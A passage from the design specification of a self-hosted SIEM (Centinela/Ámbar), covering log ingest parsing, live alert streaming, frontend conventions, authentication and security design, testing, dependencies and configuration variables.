| a string | the string | the string (the parser reads JSON from it) |
| an object | its string `message`, and in `file` the path of the log it comes from, when it says it (S68); without a message the line is rejected (`no message in object`) | the object's JSON text, whatever keys it has |
| anything else, or not JSON | rejected (`invalid NDJSON line`) | rejected (`invalid NDJSON line`) |

A string is one line: the line breaks inside it are a space, and the ones at its end are where it ends, so a shipper that sends a line with its line end sends the same line (unseen review, R11).

So an event a shipper wraps with a `message` key (Winlogbeat does) still reaches an `object` parser whole (this closed S5-09). Reading the shapes shippers give to Windows events is the Windows parser's job (§4.4).

A token is created with `POST /api/tokens` `{ label, sources?, hosts? }`: each source type at most once and at most 100 host entries, hosts lower-cased and repeats dropped. The audit entry `token.create` records the scope. The dashboard's form offers both.

## 10. Realtime

`GET /api/stream` sends `text/event-stream` with `event: alert.created` / `event: alert.updated` and the `Alert` as JSON in `data`, `event: case.changed` with `{ id }` when somebody does something in a case (S33), so that whoever is looking at it asks for it again, plus a `ping` comment every 25 seconds. The hub keeps a bounded set of clients (default 50) and drops slow clients. The web client reconnects with backoff and refetches the alerts list after reconnecting.

## 11. Frontend (`packages/web`)

- Structure: `src/app` (router, providers, layout), `src/pages`, `src/features/<area>` (alerts, cases, events, attack, rules, exceptions, ingest, hosts, connectors, overview), `src/components/ui`, `src/api` (typed client and TanStack Query hooks), `src/i18n` (`en.json`, `es.json`), `src/mocks` (MSW handlers and fixtures).
- URL search params are the source of truth for filters, so every view is shareable.
- Visual direction (S7b, `docs/decisions/S7b.md`): a true black base (dark theme by default, light alternative) with neutral greys for structure and off-white text; colour only in small areas that carry meaning: yellow for primary actions, selection and focus, red for danger only, a calm blue for links and information; severities run red, orange, amber, muted blue and grey, and charts and heat maps use one calm sequential scale. Base text 14 px with tabular numbers in Atkinson Hyperlegible Next; Atkinson Hyperlegible Mono only for raw logs, ids and code. Both fonts are self-hosted, so the dashboard makes no request to another origin.
- Severity must be readable without color: badges carry the text label and a five-pip level meter.
- Accessibility: visible focus, keyboard navigation in tables (arrow keys, Enter opens), drawers trap focus and close with Escape, charts have text alternatives. The focus is never lost with what somebody did (S61): a button keeps it while it works and after, a form that goes away leaves it in what takes its place, and a page that opens takes it when what opened it is gone.
- i18n: `en` and `es` (neutral Latin American Spanish), formatted dates and numbers per locale, technique names stay in English (official ATT&CK names).
- Characters that are not seen, or that turn around the order of the others, are written out as `‹U+202E›` where an answer of the server comes in (`src/lib/hidden-characters.ts`, S55), so no page can forget it. A request has the characters again: a filter, a link or an exception for such a name is about that name. The joiners of the scripts that need them and of the emoji stay as they are, and so do the files that are downloaded.

## 12. Security design

### 12.1 Accounts, roles and the second factor (S32)

**Accounts.** An administrator adds them in the dashboard, 200 at most. A new one has a temporary password of 80 random bits, shown once, that lasts a week and that its owner changes before anything else. The first administrator comes from one of two places, and the server does not start in production without either:

- **The configuration**, `ADMIN_USERNAME` with `ADMIN_PASSWORD_HASH`. That account is always there, nobody can disable it, and its password only changes in the configuration.
- **The dashboard** (S43), with `SETUP_CODE` and none of the other two. The page `/setup` asks for the code, a user name and a password, and signs in. Without the code the first one of the network to open that page would own the installation. It has 20 characters at least in production, a wrong one is counted like a wrong password, and it travels after the `#` of the link that the installer shows, which no browser sends to a server and which the page takes out of the address. Once there is an administrator the code opens nothing. An account that was in the configuration and is not there any more stays, disabled and without a password, for what the audit log says of it.

Either way somebody can always enter: the last administrator who can cannot be disabled nor given another role, also when two of them do it to each other at the same moment.

**Roles.** `viewer`, `analyst` and `admin`, each with all that the one before it can (`hasRole` in `packages/shared`). A route says the least that it takes with `allow(role)`, and `assertRoles` goes over all of them when the server starts and stops with the name of one that says nothing. Which one each endpoint takes is in §9.

**Signing in.** User name, password and, for an account with a second factor, a code, in one request. Without the code the answer is `401` with `code-needed` in the `path` of its errors, and the dashboard sends the three together. The server keeps nothing in between. A password is always checked, also for a name that nobody has, so that both take the same time and get the same answer.

**The second factor.** Codes of six digits every thirty seconds (TOTP, RFC 6238, SHA-1, a secret of 160 bits), taking the one before and the one after. Each code signs in once. The secret is sealed with AES-256-GCM under a key derived from `SESSION_SECRET` and bound to its account. Ten recovery codes of 80 bits, stored as hashes, each good once. Another phone and other recovery codes take the password again and a code of the one that there is, of the app or of recovery: either would be a way in without it. `REQUIRE_SECOND_FACTOR` asks it of `nobody`, `administrators` or `everybody`; whoever does not have it can only turn it on.

**What waits.** `LOGIN_MAX_FAILURES` failures of an address as one account lock the two for `LOGIN_LOCKOUT_MINUTES`, and four times as many as any account lock the address; signing in clears only the first count. An IPv6 client is its /56 network and not its address, here and in every limit per client (S41). Wrong codes are counted for the account, because whoever types them knows its password: after five in a row it waits 15 minutes, twice as long each time up to a day, and a recovery code still works. A right code takes one wrong code off the count and not all of them, and another password all (S56). Tries that come at the same moment are as many as one after another: a code is counted before it is compared, and a password looks at the lock again when its check ends (S32-14).

**What ends a session.** Signing out, its owner from another one (§12.3), another password, a second factor turned on, the account disabled, two hours without requests or twelve in all. The live stream of alerts ends with it, at once when it was this server that ended it. While there are streams, the server asks the database once a minute which of their sessions and keys are still good, so that they also end with what `npm run accounts` does and with the two hours without requests (S56).

**For the day that nobody can enter:** `npm run accounts` in the server, or `./deploy/ambar accounts` where the installer put it.

### 12.2 Keys for programs (S41)

A program asks the API with `Authorization: Bearer amb_…`, a key of 256 random bits that somebody makes in their account. Before, it had to sign in with a user name and a password, keep two cookies and do it again after some hours, so the password of an account ended up in a script.

**What it can do.** What an account of its role can, `viewer` or `analyst`, and never more than the account that made it: one whose role goes down takes its keys along. None is an administrator, so a key makes no accounts, tokens nor other keys. It does not sign in, change the account or upload files either (`requireSession({ keys: true })` is only for the routes behind the guard of the dashboard, and [the reference](api/README.md) says of each endpoint whether it takes one).

**What is asked to make one.** The password again, and a code when the account has the second factor, because the key will be good without them. Ten at most work at a time, for a year at most.

**What it does not need.** A CSRF token: no browser sends a key by itself. A request with a key is of the key, and the cookies that come with it are not looked at. An `Authorization` header that is not a key, as that of a proxy with a password of its own, is for somebody else and changes nothing.

**What ends it.** Its owner or an administrator, its last day, another password of the account, the account disabled, and the second factor turned on for the first time, since whoever only knew the password could have made it. Its live streams end with it, and it has four at most, out of the 50 of the server.

**What it is counted by.** Requests whose key does not work are counted for the client before the key is looked for, as with the tokens: past `RATE_LIMIT_AUTH_PER_MINUTE` it waits, also with a good one. A key that works has `RATE_LIMIT_KEY_PER_MINUTE` of its own.

**What only a person does.** Approve an action or say no to it (§7.6), with `allow('analyst', { peopleOnly: true })`: a program can ask for one, and nothing runs by itself.

**What is written down.** What a program changes is in the audit log with the name of the account and, in `details.key`, that of the key. The history of a case says it too, in the `key` of each entry.

### 12.3 Passkeys (S40)

A passkey is a pair of keys that a device or a password manager makes for one web page and one account. The server keeps the public half. To sign in, the device asks for a finger, a face or a PIN and signs what the server gave it, so whoever does it has the device and is its owner: there is no password nor code (WebAuthn, level 3).

**What it adds to the second factor.** A code can be written in a page that only looks like this one, and is good for some seconds. A passkey is not offered in another page, and what it signs says in which one it was.

**Making one** takes the password again, and a code when the account has the second factor, as with the keys (§12.2). Ten at most for each account. The browser makes it so that it can be found without a user name (`residentKey: required`) and always asks who it is (`userVerification: required`).

**The address.** Ámbar does not know its own name, so a passkey is good for the page where it was made: its origin, with HTTPS (or `localhost`) and the port, is written with it, and from then on it has to be the same. No browser makes one for an address of numbers. With another name of the server they stop working, and each person adds them again.

**What is checked** (`packages/server/src/auth/webauthn.ts`): that it was asked to sign in and not to be made, that the page is the one of the passkey and is not inside of another, that the challenge is of here, for this, of the last five minutes and not used before, that the passkey is for that name, that somebody was there and it knew who, and the signature, with ES256, Ed25519 or RS256. The attestation, with which a device says who made it, is neither asked for nor read.

**The challenge.** Anybody can ask for one, so nothing is kept of those that are given: it is sealed with what it is for and until when, under a key derived from `SESSION_SECRET`. The ones that a passkey signed are written in `spent_challenges` until they are too old.

**One that was copied.** Some passkeys count how many times they have signed. When one says fewer than before, or as many, there are two of it, and it opens nothing.

**It does not take the place of the second factor.** The password is still another door. Where the configuration asks for a second factor (§12.1), whoever signs in with a passkey turns it on too.

**What ends them all**: another password, the account disabled, and the second factor turned on for the first time, since whoever only knew the password could have made one. One is removed by its owner, in their account.

**Where an account is open.** Each person sees their sessions, with the address, the browser and how each one began, and ends one or all the others.

### 12.4 The provider of the organization (S40)

An organization that has Google Workspace or Microsoft 365 has accounts for everybody there, with a second factor and somebody who closes them when a person leaves. With `SIGN_IN_ISSUER` and what goes with it, the sign-in page has one more button, and each person connects their account with the one that they have there. It is one provider of OpenID Connect; Keycloak, Authentik and others do too.

**How it goes.** The authorization code flow with PKCE. The browser goes to the provider, comes back to `/api/auth/login/provider/return` with a code, and the server changes it for a token that says who it was, with the secret that only it has. Of what the provider gives, Ámbar reads that token and throws the rest away: it asks for nothing in the name of anybody.

**Who it is.** The token names a person with an identifier that never changes, `sub`, and that is what an account is connected with. An address of mail is only shown: it can change, and be of somebody else later. So nobody gets an account by having the right address, which is how others were taken. Whoever wants to sign in this way has an account first, goes in with their password, and connects it in **Your account** with the password again and a code.

**What the token has to be** (`packages/server/src/auth/id-token.ts`): signed with RS256 or ES256 by one of the keys that the provider publishes, made by the issuer of the configuration, for this client and no other, of now (two minutes of difference between the clocks), and with the number that was given to that browser. Its keys are asked for again when a token names one that is not known, once a minute at most.

**What is remembered of whoever is on the way** goes in a cookie of their browser, sealed, for ten minutes: what is asked of the token, where to go afterwards, and, to connect an account, which one and in which session. Nothing is kept in the server. An answer that comes back in another browser finds no cookie, so nobody can leave somebody else signed in to an account that is not theirs. It is the only cookie that is `SameSite=Lax`, since the page before is of the provider.

**The second factor.** Ámbar asks for its own after the provider, for the accounts that have it. `SIGN_IN_SECOND_FACTOR=provider` leaves it to the provider, for an organization that asks everybody for one there. An account without one where `REQUIRE_SECOND_FACTOR` asks for it still has to turn it on, because its password is another way in.

**Only the accounts of the organization.** The issuer of Microsoft has to have the id of a tenant: with `common` it would be any account in the world, and the server does not start. With Google, `SIGN_IN_DOMAIN` takes only the accounts of one Workspace.

**What ends it** is what ends the passkeys (§12.3). When a person leaves, close their account here too: closing the one of the provider ends one way in, and a session that is open goes on until it ends.

### 12.5 The rest

- Trust boundaries: log sources → ingest endpoint (authenticated by token); network senders → syslog collector (S16: each listener's allowed networks; TLS, with client certificates to authenticate senders; plain TCP and UDP only where configured); browser → API (session cookie plus CSRF header, S6); server → Microsoft 365 (S17: outbound HTTPS only, to `login.microsoftonline.com` and `manage.office.com`, with the organization's own application credentials); server → destinations of the notifications (S34: outbound TLS, or plain HTTP inside a private network, to the addresses that an administrator wrote); repository → rules (trusted); archive → server (S22: a file is used only if its SHA-256 is the one that was noted, and each of its lines is checked like any other input).
- Connectors (S17, §2.6): what a source answers is untrusted like a log line. Every answer is checked with zod, cut at a size limit and given a deadline, and a blob is also limited in the values it may hold before it is parsed; a redirect is never followed; a URL it hands back gets the bearer token only inside the tenant's feed on `manage.office.com`; error messages are Centinela's words with codes checked by pattern, never the source's text. Credentials are sealed with AES-256-GCM under a key derived from `CONNECTOR_SECRET_KEY`, bound to their row, and never leave the server: no API answer, log line, error or audit row carries them. Polling runs on the wall clock outside the detection engine, and the network work never holds the pipeline's queue.
- Notifications (S34, §7.4): what is sent leaves the organization, so a message has titles, levels, host names and times, and no user, address or log line. The server only connects to the addresses that an administrator wrote: the hosts of Slack, Microsoft and Telegram for those kinds, and for a webhook `https`, or `http` inside a private network, never the link-local addresses where the providers of clouds answer. No redirect is followed, and what is answered is read up to a limit and never stored or shown. Credentials are sealed like the secrets of the second factor and never leave the server but to send.
- Attacker-controlled data: every log line and every field derived from it. Rendered as text only, stored with parameterized queries, matched with linear-time regexes, never executed.
- Limits: 24 MB taken of an ingest request and 4 MB of each of its lines, 96 MB for all the requests in progress (§9), 5 MB per upload and 256 KB to recognize a file, 1,048,576 characters of a line that is JSON and 65,536 of any other, 8,192 characters per message, 32,767 per field (S70) and 131,072 for all the fields of an event (S69-07), 512 per user name (an index entry holds at most 2,704 bytes), 1,000 lines per batch, rate limits per token on ingest and per client address on `/api/auth/*` and on ingest requests without a valid token, at most `INGEST_MAX_PENDING` ingest requests in progress (`503` past it), sign-in lockout, bounded SSE clients, 100,000 events waiting in the reorder buffer, 1,000 streams per token, 10,000 alerts held after a failed write.
- A token may be scoped to source types and hosts (S11): checked on the request and on the host each parsed event names, so a compromised shipper writes only for its own hosts (§9).
- Syslog (S16): anyone can forge the source address of a UDP datagram and read or change plain TCP on the path, so every message keeps how it arrived (`syslog.transport`; only `mtls` authenticates the sender) and the sender's address (`syslog.peer`). A sender names only the hosts its configuration lists, checked by the server where the host is read, and on a listener with a client CA a certificate must be its sender's own (S16-R08, §2.4, §4.5). The collector's limits: message size, messages per second per address, connections per listener and per address, a deadline for each frame and for the TLS handshake, idle time, and the size of its spool (§2.4).
- XML (S15) is read only from Sysmon for Linux, by a reader of its one schema: no DOCTYPE, no entity but the five predefined ones, no comments, CDATA or processing instructions, three levels, 320 elements, 8 attributes of at most 1,024 characters, and at most 65,536 characters, in time linear in the input (§4.7). Nothing it reads is expanded, fetched, evaluated or used as a pattern. An event that rsyslog cut at its message size (8 KB by default), or that is longer than a line, is read up to the cut and marked `log.flags: truncated` (S15-R01): a command line padded past that size no longer hides its process, though what follows the cut is not seen; the journal keeps longer messages (§4.8).
- Sysmon for Linux's events (S15) are trusted as process, network and file events, but any local user can log under the name `sysmon` (`logger -t sysmon`). In `/var/log/syslog` nothing tells those lines from Sysmon's, so `sysmon_linux` trusts whoever can log on the host. The journal can: an entry is read as Sysmon's only when journald's own fields say the `sysmon` process wrote it as root (§4.8); otherwise it is an ordinary message, whose program is what the sender claimed, as in a syslog file.
- A line the database refuses cannot stop a shipper (S16-R09): an event PostgreSQL refuses for what it is becomes a rejected line and the rest of its batch is stored, at a cost that grows with the number of refused events (§2.3). Parsers still cut what is known to be refused (a user name too long for its index, half a surrogate pair), so this is the second line of defense, not the first.
- Event time is attacker-controlled like the rest of a log line. Detection runs on `min(ts, receivedAt)` and events dated more than a day ahead are rejected, so a timestamp from the future cannot move the detector's clock (§6.2). The saved detector state is validated like any other input before it is restored (§6.3).
- Authentication (S6, S32): accounts with a role (§12.1), passwords with argon2id, server-side sessions in PostgreSQL behind an httpOnly `__Host-centinela` cookie, CSRF double-submit (`__Host-centinela-csrf` cookie repeated in `X-CSRF-Token`) on every state-changing request, ingest tokens stored hashed, audit log of analyst actions. Over plain HTTP on localhost outside production the two cookies are `centinela-local` and `centinela-local-csrf`, without `Secure`, because WebKit refuses `Secure` cookies there (S8; `docs/SECURITY.md`).
- Headers: API responses carry `helmet` headers with `default-src 'none'` and `Cache-Control: no-store`; the HTML (nginx in Docker, Vite in development) carries a strict Content Security Policy defined in `packages/web/security/headers.ts`.
- Secrets only in environment variables; production refuses to start with development defaults, or with neither the admin credentials nor a setup code.
- `docs/THREAT_MODEL.md` has the full analysis; `docs/SECURITY.md` the operator's guide.

## 13. Testing strategy

| Layer | Tooling | Examples |
| --- | --- | --- |
| Unit | Vitest | parser cases, modifiers, condition grammar, correlation windows, alert dedup |
| Golden | Vitest | SigmaHQ regression samples must match their rules; content-pack fixtures (S7) |
| API | Vitest + Supertest + real PostgreSQL | each endpoint, validation errors, pagination |
| End to end | Vitest | loggen `--small` → pipeline → alerts compared with `ground-truth.json`; Fluent Bit's records sent as a host's generated configuration says raise the same alerts as the same events in other shapes (S14) |
| Captures | Vitest + real PostgreSQL | each sanitized capture in `scripts/captures/captures.json` through the ingest endpoint, with the accepted lines and alerts it must give; no address, SID, e-mail address or SSH key fingerprint outside the placeholders (S14) |
| UI | Vitest + React Testing Library + MSW | filters, triage actions, i18n parity, hostile strings |
| Collector | Vitest, real sockets, certificates made with `openssl` in the test | framing, TLS, allowed networks, the hosts and certificate names of senders, limits, the spool across an outage and a restart; end to end with the server (S16) |
| Reference | in every test of the server | each JSON answer of the API, and each query and body that it took, is read with the schema that the reference says for that endpoint and status, and nothing can be missing or be more (S47, `test/helpers/reference.ts`) |
| Hostile input | Vitest | XML with entities, a DOCTYPE, deep nesting and a megabyte of attributes rejected within a time bound, and an event that ends early read up to the cut within it (S15, `test/parsers/sysmon-linux-xml.test.ts`, `sysmon-linux-cut.test.ts`) |
| Connectors | Vitest + real PostgreSQL, an injected `fetch` and clock | pages built from Microsoft's documented format, and 32 anonymized records of a trial tenant (S17-T01), replayed through the connector: every record stored once across restarts, a failed transaction and failed pages; backoff, `Retry-After` and lost content without waiting; the token kept to the tenant's feed; no credential in any answer, audit row or log line (S17). `m365-network.test.ts` talks to HTTP servers on the test machine through Node's own `fetch`: redirects, answers without end and compressed ones (S17 review) |

Tests never call external networks: the test app gives connectors a `fetch` that fails, and the connector tests that use real sockets map Microsoft's host names to servers they start on `127.0.0.1`. Database tests use a throwaway schema.

## 14. Dependencies (installed by S0)

- Root (dev): `typescript`, `eslint`, `@eslint/js`, `typescript-eslint`, `eslint-plugin-react-hooks`, `eslint-plugin-react-refresh`, `eslint-plugin-regexp` (S81), `globals`, `prettier`, `vitest`, `@vitest/coverage-v8`, `tsx`, `concurrently`.
- `packages/shared`: `zod`.
- `packages/server`: `express`, `helmet`, `express-rate-limit`, `pg`, `pg-copy-streams` (S20b), `node-pg-migrate`, `pino`, `pino-http`, `yaml`, `uuid`, `ipaddr.js`, `mmdb-lib` (S28-06); dev: `@types/express`, `@types/pg`, `@types/pg-copy-streams`, `supertest`, `@types/supertest`, `pino-pretty`, `re2-wasm` (the tests compare the expressions with it, S30c), `wasmoon` (Lua in WebAssembly: the tests run the filter of a host's configuration with it, connect-and-leave review).
- `packages/web`: `react`, `react-dom`, `react-router`, `@tanstack/react-query`, `recharts`, `i18next`, `react-i18next`, `clsx`, `lucide-react`, `qr` (S32-12); dev: `vite`, `@vitejs/plugin-react`, `tailwindcss`, `@tailwindcss/vite`, `@testing-library/react`, `@testing-library/jest-dom`, `@testing-library/user-event`, `jsdom`, `msw`.
- `packages/loggen`: no runtime dependencies (own PRNG); uses `@centinela/shared` types.
- `packages/collector` (S16): `yaml`, `zod`, `ipaddr.js`, the server's own versions; nothing else at run time. Tests generate certificates with the `openssl` command.
- Later sessions may add: `argon2` (S6, added to `packages/server`), a CSP helper if needed (S6: not needed, the policy is a plain string in `packages/web/security/headers.ts`).

## 15. Configuration

| Variable | Development default | Notes |
| --- | --- | --- |
| `NODE_ENV` | `development` | `production` enables strict checks |
| `PORT` | `3000` | API server |
| `DATABASE_URL` | `postgres://centinela:centinela@localhost:5432/centinela` | |
| `LOG_LEVEL` | `info` | pino level |
| `INGEST_TOKEN` | `dev-ingest-token-change-me` | required, at least 32 characters, in production |
| `SYSLOG_TOKEN` | none | S65; what the syslog collector of the installation shows to the server (§2.4), at least 32 characters in production and never the `INGEST_TOKEN`. Unset, there is no such collector. `./deploy/ambar syslog on` writes it |
| `SYSLOG_PORT` | `514` | S65; where the devices send, over TCP and UDP, which the dashboard tells whoever adds one |
| `RULES_DIR` | `./rules` | |
| `CONTENT_DIR` | `./content` | S7 |
| `TRUST_PROXY` | `false` | set when behind a reverse proxy (rate limiting, lockout and audit by client IP): a hop count (1–32) or a comma-separated list of proxy addresses, subnets or `loopback`/`linklocal`/`uniquelocal`; `true` is refused (S6) |
| `ADMIN_USERNAME` | `admin` | S6; required in production, unless there is a `SETUP_CODE` |
| `ADMIN_PASSWORD_HASH` | argon2id hash of `centinela-dev` | S6; required in production (`npm run hash-password`) unless there is a `SETUP_CODE`, argon2id with m ≥ 19456 and t ≥ 2, never the development password |
| `SETUP_CODE` | none | S43; without `ADMIN_USERNAME` and `ADMIN_PASSWORD_HASH`, the code with which the first administrator is created in the dashboard (§12.1), at least 20 characters in production. With either of them it does nothing |
| `HTTPS_CA_FILE` | none | S43; the certificate, as PEM, of whoever signed the one of the dashboard, when machines do not know it: the configuration of each host carries it (§2.5). Relative to the root of the repository |
| `SESSION_SECRET` | `dev-session-secret-change-me` | S6; keys session ids and CSRF tokens, and seals the second factors (S32), the credentials of the destinations and the actions, and what was done (S41); required, at least 32 characters, in production. With another one everybody signs in again |
| `SESSION_SECRET_PREVIOUS` | none | S41; the one that `SESSION_SECRET` takes the place of, for one start: what it sealed is sealed again with the new one (§8.19). Without it the codes of the apps, the destinations and the actions have to be set again |
| `SESSION_IDLE_MINUTES`, `SESSION_MAX_HOURS` | `120`, `12` | S6; idle and absolute session lifetime (at most 168 hours) |
| `LOGIN_MAX_FAILURES`, `LOGIN_LOCKOUT_MINUTES` | `5`, `15` | S6; failed sign-ins of an address as one account before both wait, four times as many as any account, and wrong codes of an account (§12.1) |
| `REQUIRE_SECOND_FACTOR` | `nobody` | S32; whose accounts have to have a second factor: `nobody`, `administrators` or `everybody` (§12.1) |
| `DASHBOARD_URL` | none | S40; how people open the dashboard, such as `https://siem.company.lan`; needed for a provider, and written by the installer. With `https`, the server says when the certificate of that name is about to end (§7.7) |
| `HTTPS_CHECK_ADDRESS` | the one of `DASHBOARD_URL` | S58; where the server finds who has that certificate, such as `proxy:443`, which is what the installer writes |
| `SIGN_IN_ISSUER`, `SIGN_IN_CLIENT_ID`, `SIGN_IN_CLIENT_SECRET` | none | S40; the provider of OpenID Connect with which people sign in, all three or none (§12.4). With Microsoft the issuer has the id of the tenant |
| `SIGN_IN_DOMAIN` | none | S40; with Google, the domain of the only Workspace whose accounts are taken |
| `SIGN_IN_NAME` | `Google`, `Microsoft` or the host of the issuer | S40; what the button says |
| `SIGN_IN_SECOND_FACTOR` | `ambar` | S40; who asks for the second factor of whoever signs in with the provider: `ambar` or `provider` |
| `RATE_LIMIT_INGEST_PER_MINUTE`, `RATE_LIMIT_UPLOAD_PER_MINUTE`, `RATE_LIMIT_AUTH_PER_MINUTE`, `RATE_LIMIT_KEY_PER_MINUTE` | `120`, `120`, `30`, `300` | S1's constants, moved to configuration in S6. Ingest is per token since S11; uploads and sign-ins per client IP, with five times the budget of uploads to recognize files (S73) and ten times the sign-in budget for all of `/api/auth/*` (S6b-01), and the auth budget also limits requests without a valid token or key, per client IP (§9). The last one is of each key of a program (S41, §12.2) |
| `INGEST_MAX_PENDING` | `16` | S11; `/api/ingest` requests in progress at once before the next is `503` with `Retry-After` (§9); 1 to 1,000 |
| `INGEST_MAX_PENDING_PER_TOKEN` | `4` | S11; how many of those places one token may hold before its next request is `429` with `Retry-After` (§9); 1 to 1,000 |
| `REORDER_WINDOW_SECONDS` | `10` | S12; how far behind the newest event the reorder buffer waits (§6.2). Must exceed the shippers' flush interval plus clock differences between hosts; `0` evaluates on arrival; at most 3,600 |
| `REORDER_IDLE_MS` | `5000` | S12; with no ingest call for this long, everything buffered is evaluated. Must exceed the shippers' flush interval |
| `REORDER_MAX_EVENTS` | `100000` | S12; bound on buffered events (1,000 to 5,000,000) |
| `MAX_FUTURE_SKEW_SECONDS` | `86400` | S12; events dated further ahead of the receive time are rejected. The same day of tolerance RFC 3164 timestamps already have (§4.1); at most a week |
| `DETECTOR_CHECKPOINT_SECONDS` | `15` | S12; how often the detector's state is saved while it changes (§6.3) |
| `STUCK_AFTER_SECONDS` | `60` in production, `0` in development | S74; after how long in the same line, event or request the server ends, to start again without it (§7.9). From 10 to 3,600, or 0, which looks at nothing |
| `EVENT_RETENTION_DAYS` | none | S19; how many days events are kept after their day ends (§8.5), 1 to 3,650. Unset, they are never removed for their age |
| `EVENT_RETENTION_GB` | none | S19; the most disk the days of events may take before the oldest leave, in GB of 10⁹ bytes. Unset, no limit |
| `DISK_RESERVE_GB` | `1` | S41; the room of the disk, in GB of 10⁹ bytes, that is never used for events (§7.7). 0: none |
| `INGEST_TOKEN_GB_PER_DAY` | `5` | S41; how much of its logs each token can bring in a day, before it is told to wait (§7.7). 0: no limit |
| `EVENT_ARCHIVE_DIR` | none | S22; the folder where events are written before the retention removes them (§8.8), relative to the root of the repository. Unset, there is no archive and what leaves is gone. With Docker Compose it is a folder of the machine, which the server sees as `/var/lib/centinela/archive` |
| `COUNTRY_DATABASE` | `./data/countries.mmdb` | S28; a database of countries in the MMDB format (§7.2), relative to the root of the repository. No country is shown while there is no file there. `npm run countries:update` writes it. With Docker Compose it is in the volume `countries` |
| `CONNECTOR_SECRET_KEY` | none | S17; 32 random bytes in base64 (`openssl rand -base64 32`), from which the key that seals connector credentials is derived (§2.6). Without it connectors neither run nor can be added, and the server says so at start-up. Changing it makes the stored secrets unreadable: each connector then asks for its secret again, unless the one before is in `CONNECTOR_SECRET_KEY_PREVIOUS` |
| `CONNECTOR_SECRET_KEY_PREVIOUS` | none | S41; the one that `CONNECTOR_SECRET_KEY` takes the place of, for one start |
| `AI_URL`, `AI_MODEL` | none | S37; with which AI the summaries of the cases are written, both or none (§7.8): where its API begins, such as `https://api.example.com/v1` or `http://10.0.0.5:11434/v1`, and the name of the model. `http` is only for an address of the own network |
| `AI_KEY` | none | S37; its key, needed for a service that is not in the own network |
| `METRICS_TOKEN` | none | S46; the bearer token to read `GET /api/metrics` (§7.7), at least 32 characters in production. Unset, there are no metrics |
| `DATABASE_DISK` | the root of the repository | S46; a folder of the disk where the database is, when it is not the one of the server. The page of Health says how much room it has |
| `VITE_USE_MOCKS` | `false` | web: use MSW instead of the API |
| `VITE_ONLINE_DEMO` | empty | web build: `npm run demo:online` sets it to `true` for a page with no API behind it (S51) |
| `BACKUP_DIR`, `BACKUP_TIME`, `BACKUP_TIMEZONE`, `BACKUP_KEEP_DAYS` | a volume of Docker, `03:00`, `UTC`, `14` | S45; only of `deploy/compose.yml`: where the copies go, at which hour and in which time zone, and for how many days they stay (§8.18). The server does not read them |
| `COLLECTOR_CONFIG` | `collector.yml` | collector (S16): its YAML file, also `--config <path>`. Its keys are explained in `packages/collector/collector.example.yml`, and those of a sender in §2.4 |
| `COLLECTOR_TOKEN` | none | collector (S16): its ingest token; without it, the file `server.token_file` names |
| `COLLECTOR_LOG_LEVEL` | `info` | collector (S16): `debug`, `info`, `warn` or `error` |
| `VITE_PUBLIC_URL` | empty | web build: public origin of the dashboard for link previews (S7b-18); empty leaves the card tags out |

## 16. Phase 1 contracts (version 0.2)

**Status: planned.** This section is the contract for the sessions of phase 1 that are not built yet ([PLAN.md](PLAN.md), [ROADMAP.md](ROADMAP.md)). The session that builds a part moves it into the sections above (§2.3, §3, §4, §6, §8, §9, §12, §15) and removes it from here, so this section empties as phase 1 closes; the numbers of removed parts are not reused. A session may change a detail when building shows it is wrong: it records the change in its decision file and updates this section in the same pull request.

Built so far: S12 (organizations, streams, the ordering of live events and the detector checkpoint, which were §16.1 and §16.3 to §16.5) is now §6.2, §6.3 and §8.1. S11 (ingest v2, which was §16.2) is now §2.3, §4, §5.3, §8.2, §9, §12 and §15. S13 (the Windows event log, the `windows_event` and `sysmon` rows of §16.6) is now §3.1, §4, §4.3, §4.4 and §6.1. S14 (hosts and system alerts, which was §16.7) is now §2.5, §3.2, §4.4, §7.1, §8.3 and §9. S16 (syslog and the firewall, two rows of §16.6) is now §2.1, §2.4, §3.1, §4, §4.5, §4.6, §12, §13, §14 and §15. S15 (Sysmon for Linux and journald, two rows of §16.6) is now §2.1, §2.2, §3.1, §4, §4.3, §4.5, §4.7, §4.8, §12 and §13. S17 (the Microsoft 365 connector, the `m365_audit` row of §16.6 and `CONNECTOR_SECRET_KEY`, which was §16.8) is now §2.1, §2.3, §2.6, §3.1, §4, §4.9, §6.1, §8.4, §9, §12, §13 and §15.

### 16.6 Sources of phase 1

Every source this table listed is built and described in §4; its last rows were `sysmon_linux` and `journald` (S15) and `m365_audit` (S17).

Rules for every new parser: the event's own time and host when it carries them, the `IngestContext` otherwise; keys that are not valid field names are left out of `fields`; XML is read by a small parser for the one schema it expects, with no entities and no DOCTYPE; no library that evaluates what it reads.

